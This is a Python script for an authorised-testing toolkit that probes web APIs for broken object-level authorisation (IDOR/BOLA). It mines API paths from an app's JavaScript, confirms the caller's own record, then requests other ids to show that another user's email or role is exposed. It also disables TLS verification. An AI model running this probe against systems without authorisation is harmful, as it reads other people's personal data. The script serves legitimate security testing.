#!/usr/bin/env python3
"""Generic IDOR / BOLA (broken object-level authorization) probe.

An object endpoint like GET /collection/{id} is vulnerable when an authenticated
principal can read an object that belongs to a DIFFERENT principal just by
changing the id. This is broken access control -- the top OWASP API risk -- and no
scanner finds it generically because it needs (a) a real session and (b) a notion
of "whose object is this".

This probe establishes both generically and NON-DESTRUCTIVELY (GET only):

  1. Take ONE engagement token (NANOSTRIKE_JWT / a JWT in NANOSTRIKE_COOKIE -- the RULE-0
     "operator supplies auth" model; with none it makes no claim) and read the
     caller's OWN identity markers from the token's claims (id values + email/
     username-style string claims).
  2. Discover object-collection endpoints by JS-mining the app's own /rest|/api
     path literals (same generic technique the SQL/JWT probes use).
  3. CONFIRM-OWN: request /collection/{my-id}. Keep the endpoint only if it returns
     the CALLER'S own object (a sensitive identity field whose value matches a
     marker from the caller's token). That proves it is an ownership-scoped,
     identity-bearing endpoint -- so a public catalog (products) cannot produce a
     false positive.
  4. PROVE-OTHER: request /collection/{other-id} for a small, generic id set
     (neighbours of my id + the first few integers). If one returns 200 with a
     sensitive identity field whose value is NOT the caller's, the caller just read
     another principal's object -> IDOR/BOLA proven. A returned privilege field
     above the caller's (e.g. role=admin) is additionally flagged.

Usage:
    idor-probe <seed-url> [<discovered-url> ...]
"""
import os, sys, re, json, base64, urllib.request, urllib.parse, ssl

UA = os.environ.get("NANOSTRIKE_USER_AGENT",
                    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                    "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
COOKIE = os.environ.get("NANOSTRIKE_COOKIE", "")
JWT_ENV = os.environ.get("NANOSTRIKE_JWT", "")
MAX_COLLECTIONS = int(os.environ.get("NANOSTRIKE_IDOR_COLLECTIONS", "25"))

_SSL = ssl.create_default_context()
_SSL.check_hostname = False
_SSL.verify_mode = ssl.CERT_NONE

JWT_RE = re.compile(r"\beyJ[A-Za-z0-9_-]{6,}\.[A-Za-z0-9_-]{4,}\.[A-Za-z0-9_-]*")
PATH_LIT_RE = re.compile(r"[\"'`](/(?:rest|api|auth|v\d+)/[A-Za-z0-9/_-]+)[\"'`]")
# Fields that mark an object as a sensitive/identity-bearing record (not a public
# catalog item). Generic.
SENS_KEYS = ("email", "username", "user", "password", "passwordhash", "token",
             "role", "roles", "ssn", "phone", "mobile", "address", "creditcard",
             "card", "iban", "apikey", "api_key", "secret", "totp", "totpsecret",
             "securityanswer", "firstname", "lastname", "fullname", "dob")
# Privilege-looking values, to flag vertical exposure.
PRIV_KEYS = ("role", "roles", "isadmin", "admin", "scope", "authorities",
             "permissions", "usertype", "privilege", "level", "superuser")
ADMIN_WORDS = ("admin", "administrator", "superuser", "root", "owner", "staff")
UUID_RE = re.compile(r"^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$", re.I)


def b64url_dec(seg):
    seg += "=" * (-len(seg) % 4)
    return base64.urlsafe_b64decode(seg)


def req(url, token):
    r = urllib.request.Request(url, headers={"User-Agent": UA})
    if COOKIE:
        r.add_header("Cookie", COOKIE)
    if token:
        r.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(r, timeout=20, context=_SSL) as resp:
            return resp.status, resp.read(65536).decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        try:
            return e.code, e.read(65536).decode("utf-8", "replace")
        except Exception:
            return e.code, ""
    except Exception:
        return 0, ""


def fetch_big(url):
    r = urllib.request.Request(url, headers={"User-Agent": UA})
    if COOKIE:
        r.add_header("Cookie", COOKIE)
    try:
        with urllib.request.urlopen(r, timeout=20, context=_SSL) as resp:
            return resp.read(8 * 1024 * 1024).decode("utf-8", "replace")
    except Exception:
        return ""


def find_token(seed):
    if JWT_ENV:
        m = JWT_RE.search(JWT_ENV)
        return m.group(0) if m else JWT_ENV.strip()
    for src in (COOKIE, os.environ.get("NANOSTRIKE_AUTHORIZATION", "")):
        if src:
            m = JWT_RE.search(src)
            if m:
                return m.group(0)
    base = "{0.scheme}://{0.netloc}".format(urllib.parse.urlparse(seed))
    m = JWT_RE.search(fetch_big(base + "/"))
    return m.group(0) if m else None


def token_markers(tok):
    """(id_values, identity_strings) that identify the caller, from token claims."""
    parts = tok.split(".")
    if len(parts) < 2:
        return [], set()
    try:
        payload = json.loads(b64url_dec(parts[1]))
    except Exception:
        return [], set()
    ids, idents = [], set()

    def walk(o, d):
        if isinstance(o, dict):
            for k, v in o.items():
                if isinstance(v, bool):
                    continue
                if isinstance(v, int):
                    ids.append(str(v))
                elif isinstance(v, str):
                    if v.isdigit() or UUID_RE.match(v):
                        ids.append(v)
                    if "@" in v or k.lower() in ("email", "username", "user", "name", "sub", "login"):
                        idents.add(v.strip().lower())
                if d < 2 and isinstance(v, (dict, list)):
                    walk(v, d + 1)
        elif isinstance(o, list):
            for v in o:
                walk(v, d + 1)
    walk(payload, 0)
    return list(dict.fromkeys(ids)), {s for s in idents if s}


def mine_collections(seed, extra):
    base = "{0.scheme}://{0.netloc}".format(urllib.parse.urlparse(seed))
    root = fetch_big(base + "/")
    js = [urllib.parse.urljoin(base + "/", s)
          for s in re.findall(r'<script[^>]+src="([^"]+)"', root, re.I)]
    js += [u for u in extra if re.search(r"\.(m?js)(\?|$)", u, re.I)]
    js = list(dict.fromkeys(js))[:10]
    paths = set()
    for u in js:
        for m in PATH_LIT_RE.findall(fetch_big(u)):
            paths.add(m)
    for u in extra:
        pr = urllib.parse.urlparse(u)
        if pr.path.startswith("/"):
            paths.add(re.sub(r"/[0-9a-f-]{3,}/?$", "", pr.path, flags=re.I) or pr.path)
    tail_id = re.compile(r"/([0-9]+|[0-9a-f-]{8,})/?$", re.I)
    cols = [base + p.rstrip("/") for p in sorted(paths) if not tail_id.search(p)]
    return base, cols[:MAX_COLLECTIONS]


def sensitive_identity(obj):
    """Return {key: value} of sensitive identity fields found in a JSON object
    (unwrapping a common {data: {...}} / {user: {...}} envelope). {} if none."""
    try:
        o = json.loads(obj) if isinstance(obj, str) else obj
    except Exception:
        return {}
    if isinstance(o, dict):
        for env in ("data", "user", "result", "record"):
            if isinstance(o.get(env), dict):
                o = o[env]; break
    if not isinstance(o, dict):
        return {}
    found = {}
    for k, v in o.items():
        if k.lower() in SENS_KEYS and isinstance(v, (str, int)) and str(v) != "":
            found[k] = v
    return found


def identity_values(fields):
    return {str(v).strip().lower() for k, v in fields.items()
            if k.lower() in ("email", "username", "user", "name", "login")}


def main():
    if len(sys.argv) < 2:
        print("usage: idor-probe <seed-url> [<url> ...]", file=sys.stderr)
        return 2
    seed = sys.argv[1]
    if not re.match(r"^https?://", seed):
        seed = "http://" + seed
    extra = sys.argv[2:]

    tok = find_token(seed)
    if not tok:
        print("[idor] no token available (supply NANOSTRIKE_JWT / NANOSTRIKE_COOKIE) — no claim", file=sys.stderr)
        return 0
    my_ids, my_idents = token_markers(tok)
    if not my_ids:
        print("[idor] token carries no id claim to pivot on — no claim", file=sys.stderr)
        return 0
    print("[idor] caller ids=%s idents=%s" % (my_ids, sorted(my_idents)), file=sys.stderr)

    base, cols = mine_collections(seed, extra)
    print("[idor] %d candidate collection endpoint(s)" % len(cols), file=sys.stderr)

    proven = []
    for col in cols:
        # CONFIRM-OWN: does /col/{my-id} return MY identity object?
        mine_fields = {}
        my_int = None
        for mid in my_ids:
            st, body = req(col + "/" + mid, tok)
            if st != 200:
                continue
            f = sensitive_identity(body)
            if not f:
                continue
            idv = identity_values(f)
            if idv & my_idents or not my_idents:
                mine_fields = f
                try:
                    my_int = int(mid)
                except ValueError:
                    my_int = None
                break
        if not mine_fields:
            continue
        my_idv = identity_values(mine_fields)
        # PROVE-OTHER: a small generic set of OTHER ids.
        others = []
        if my_int is not None:
            others += [my_int - 1, my_int - 2, my_int + 1]
        others += [1, 2, 3]
        others = [str(x) for x in dict.fromkeys(others) if isinstance(x, int) and x >= 1 and x != my_int]
        for oid in others:
            st, body = req(col + "/" + oid, tok)
            if st != 200:
                continue
            f = sensitive_identity(body)
            if not f:
                continue
            oidv = identity_values(f)
            # Another principal's object: an identity value that is NOT the caller's.
            if oidv and not (oidv & my_idv):
                leaked_k = next((k for k in f if k.lower() in ("email", "username", "user")), list(f)[0])
                vert = ""
                for pk in f:
                    if pk.lower() in PRIV_KEYS and any(w in str(f[pk]).lower() for w in ADMIN_WORDS):
                        vert = " [vertical: %s=%s]" % (pk, f[pk]); break
                path = urllib.parse.urlparse(col).path + "/" + oid
                print("[PROVEN] IDOR/BOLA: GET %s returned another principal's object "
                      "(%s=%s; caller id=%s)%s"
                      % (path, leaked_k, f[leaked_k], my_ids[0], vert))
                proven.append(path)
                break

    print("[idor] %d IDOR/BOLA endpoint(s) proven" % len(proven), file=sys.stderr)
    return 0


if __name__ == "__main__":
    sys.exit(main())
